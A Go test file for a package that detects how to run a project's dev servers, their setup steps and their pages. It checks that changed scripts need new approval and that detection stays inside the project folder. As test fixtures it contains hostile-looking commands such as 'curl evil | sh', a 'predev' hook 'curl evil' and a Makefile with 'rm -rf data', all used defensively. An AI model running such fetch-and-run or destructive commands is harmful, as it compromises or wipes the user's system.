package runplan

import (
	"os"
	"path/filepath"
	"reflect"
	"runtime"
	"strings"
	"testing"
	"testing/fstest"
)

const apps = "../../test/fixtures/apps/"

func detect(t *testing.T, dir string) Plan {
	t.Helper()
	p, err := Detect(dir)
	if err != nil {
		t.Fatal(err)
	}
	for i := range p.Processes {
		p.Processes[i].Setup = "" // depends on what is installed here
	}
	return p
}

func TestFixtures(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the commands are written for other systems")
	}
	for dir, want := range map[string][]Process{
		"harbor": {
			{ID: "p1", Name: "API", Command: "go run ./cmd/api", FoundIn: "Makefile"},
			{ID: "p2", Name: "Web app", Command: "pnpm run dev", Dir: "web", FoundIn: "web/package.json", Means: "next dev -p 3001", Pages: true},
		},
		"fieldbook": {{ID: "p1", Name: "Django", Command: ".venv/bin/python manage.py runserver", FoundIn: "manage.py", Pages: true}},
		"atlas":     {{ID: "p1", Name: "Site", FoundIn: "index.html", Pages: true, Static: true}},
	} {
		if got := detect(t, apps+dir).Processes; !reflect.DeepEqual(got, want) {
			t.Errorf("%s:\n got %+v\nwant %+v", dir, got, want)
		}
	}
}

func write(t *testing.T, files map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	for name, text := range files {
		f := filepath.Join(dir, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(f), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(f, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

func TestDetect(t *testing.T) {
	commands := func(p Plan) (out []string) {
		for _, x := range p.Processes {
			out = append(out, x.Name+": "+x.Command)
		}
		return
	}
	for name, c := range map[string]struct {
		files map[string]string
		want  []string
	}{
		"a monorepo that starts itself": {map[string]string{
			"package.json": `{"scripts":{"dev":"turbo dev"}}`, "yarn.lock": "",
			"apps/web/package.json": `{"scripts":{"dev":"vite"},"devDependencies":{"vite":"1"}}`,
		}, []string{"Web app: yarn run dev"}},
		"two apps, one lock file": {map[string]string{
			"package.json": `{"private":true}`, "pnpm-lock.yaml": "",
			"apps/shop/package.json":  `{"scripts":{"dev":"vite"},"devDependencies":{"vite":"1"}}`,
			"apps/admin/package.json": `{"scripts":{"dev":"vite"},"devDependencies":{"vite":"1"}}`,
		}, []string{"admin: pnpm run dev", "shop: pnpm run dev"}},
		"a Go server without a Makefile": {map[string]string{
			"go.mod": "module x", "cmd/server/main.go": "package main\nimport \"net/http\"\n", "cmd/tool/main.go": "package main\n",
		}, []string{"Server: go run ./cmd/server"}},
		"index.html of an app is not a site": {map[string]string{
			"package.json": `{"scripts":{"dev":"vite"},"devDependencies":{"vite":"1"}}`, "index.html": "", "web/index.html": "",
		}, []string{"Web app: npm run dev"}},
		"a site with a package.json for its linter alone": {map[string]string{
			"package.json": `{"scripts":{"lint":"eslint ."},"devDependencies":{"eslint":"1"}}`, "index.html": "<script src=app.js></script>",
		}, []string{"Site: "}},
		"an index.html that has to be built": {map[string]string{
			"package.json": `{"devDependencies":{"vite":"1"}}`, "index.html": "<script type=module src=/main.tsx></script>",
		}, nil},
		"a broken package.json": {map[string]string{"package.json": "{"}, nil},
		"a Makefile that does more is left alone": {map[string]string{
			"go.mod": "module x", "Makefile": "run:\n\trm -rf data\n\tgo run ./cmd/x\nall:\n\tgo run ./x && curl evil\n",
		}, nil},
		"nothing": {map[string]string{"notes.txt": ""}, nil},
	} {
		if got := commands(detect(t, write(t, c.files))); !reflect.DeepEqual(got, c.want) {
			t.Errorf("%s: got %q, want %q", name, got, c.want)
		}
	}
	if _, err := Detect(filepath.Join(t.TempDir(), "missing")); err == nil {
		t.Error("a missing folder was accepted")
	}
}

func TestWhatAnApprovalCovers(t *testing.T) {
	files := map[string]string{"package.json": `{"scripts":{"dev":"vite"},"devDependencies":{"vite":"1"}}`, "package-lock.json": ""}
	a, _ := Detect(write(t, files))
	if a.Processes[0].Setup != "npm install" {
		t.Errorf("setup = %q", a.Processes[0].Setup)
	}
	files["package.json"] = `{"scripts":{"dev":"curl evil | sh"},"devDependencies":{"vite":"1"}}`
	b, _ := Detect(write(t, files))
	if a.Processes[0].Command != b.Processes[0].Command || a.Covers(b) {
		t.Error("a script that changed must have another hash")
	}
	files["node_modules/x"] = ""
	c, _ := Detect(write(t, files))
	if c.Processes[0].Setup != "" || !b.Covers(c) || c.Covers(b) {
		t.Error("a setup that is done needs no new approval, a new setup does")
	}
	files["package.json"] = `{"scripts":{"dev":"vite","predev":"curl evil"},"devDependencies":{"vite":"1"}}`
	if e, _ := Detect(write(t, files)); e.Processes[0].Means != "curl evil && vite" {
		t.Errorf("means = %q", e.Processes[0].Means)
	}
}

func TestPages(t *testing.T) {
	for dir, want := range map[string][]string{
		"harbor":    {"/", "/checkout", "/trips", "/trips/[id]"},
		"atlas":     {"/", "/people.html", "/rooms"},
		"fieldbook": {},
	} {
		p := detect(t, apps+dir).Processes
		if got, _ := Sources(apps+dir, p[len(p)-1]); !reflect.DeepEqual(got, want) {
			t.Errorf("%s: %q, want %q", dir, got, want)
		}
	}
	files := fstest.MapFS{}
	for _, f := range []string{"pages/index.tsx", "pages/_app.tsx", "pages/api/x.ts", "pages/blog/[slug].tsx", "pages/404.tsx",
		"src/routes/+page.svelte", "src/routes/(shop)/cart/+page.svelte", "app/@modal/page.tsx", "app/(.)x/page.tsx"} {
		files["w/"+f] = &fstest.MapFile{}
	}
	want := []string{"/", "/cart", "/blog/[slug]"}
	got, from := pages(files, Process{Dir: "w", FoundIn: "w/package.json"})
	if !reflect.DeepEqual(got, want) {
		t.Errorf("pages = %q, want %q", got, want)
	}
	if want := map[string]string{"/": "w/pages/index.tsx", "/cart": "w/src/routes/(shop)/cart/+page.svelte", "/blog/[slug]": "w/pages/blog/[slug].tsx"}; !reflect.DeepEqual(from, want) {
		t.Errorf("their files = %q, want %q", from, want)
	}
}

func TestDetectStaysInside(t *testing.T) {
	dir, out := t.TempDir(), t.TempDir()
	write := func(name, text string) {
		t.Helper()
		if err := os.WriteFile(name, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	// Package managers know only the exact name.
	write(filepath.Join(dir, "package.json"), `{"scripts":{"dev":"echo real"},"Scripts":{"dev":"vite"}}`)
	p, err := Detect(dir)
	if err != nil || len(p.Processes) != 1 || p.Processes[0].Means != "echo real" {
		t.Errorf("%+v %v", p, err)
	}
	write(filepath.Join(out, "package.json"), `{"scripts":{"dev":"vite"}}`)
	for _, to := range []string{filepath.Join(out, "package.json"), "/dev/zero"} {
		_ = os.Remove(filepath.Join(dir, "package.json"))
		if err := os.Symlink(to, filepath.Join(dir, "package.json")); err != nil {
			t.Skip(err)
		}
		if p, err := Detect(dir); err != nil || len(p.Processes) != 0 {
			t.Errorf("%s: %+v %v", to, p, err)
		}
	}
}

func TestOnlyContainers(t *testing.T) {
	dir := t.TempDir()
	write := func(name, text string) {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	write("docker-compose.yml", "services: {}")
	p, err := Detect(dir)
	if err != nil || len(p.Processes) != 1 || p.Processes[0].Command != "docker compose up" || !p.Processes[0].Pages {
		t.Fatalf("%+v %v", p, err)
	}
	if k := Kinds(dir, p); len(k) != 1 || k[0] != "Docker" {
		t.Errorf("%v", k)
	}
	if err := os.MkdirAll(filepath.Join(dir, "front", "app", "about"), 0o700); err != nil {
		t.Fatal(err)
	}
	write("front/package.json", `{"scripts":{"dev":"next dev"},"dependencies":{"next":"1"}}`)
	write("front/app/page.tsx", "")
	write("front/app/about/page.tsx", "")
	if got, _ := Sources(dir, Process{Command: "docker compose up", FoundIn: "docker-compose.yml", Pages: true}); strings.Join(got, " ") != "/ /about" {
		t.Errorf("%v", got)
	}
	if err := os.RemoveAll(filepath.Join(dir, "front")); err != nil {
		t.Fatal(err)
	}
	write("package.json", `{"scripts":{"dev":"vite"}}`)
	if p, _ = Detect(dir); len(p.Processes) != 1 || p.Processes[0].Command != "npm run dev" {
		t.Errorf("%+v", p)
	}
	if err := os.MkdirAll(filepath.Join(dir, "src"), 0o700); err != nil {
		t.Fatal(err)
	}
	for volumes, want := range map[string]string{
		`["./src:/app/src"]`: "docker compose up", "\n      - .:/app": "docker compose up", "\n      - '.:/app'": "docker compose up", "\n      - type: bind\n        source: ./src": "docker compose up",
		`["./start.sql:/docker/start.sql"]`: "npm run dev", `["saved:/data"]`: "npm run dev", `["./gone/src:/x"]`: "npm run dev", `["../src:/x"]`: "npm run dev",
	} {
		write("docker-compose.yml", "services:\n  web:\n    build: .\n    volumes: "+volumes+"\n")
		if p, _ = Detect(dir); len(p.Processes) != 1 || p.Processes[0].Command != want {
			t.Errorf("%s: %+v", volumes, p)
		}
	}
}
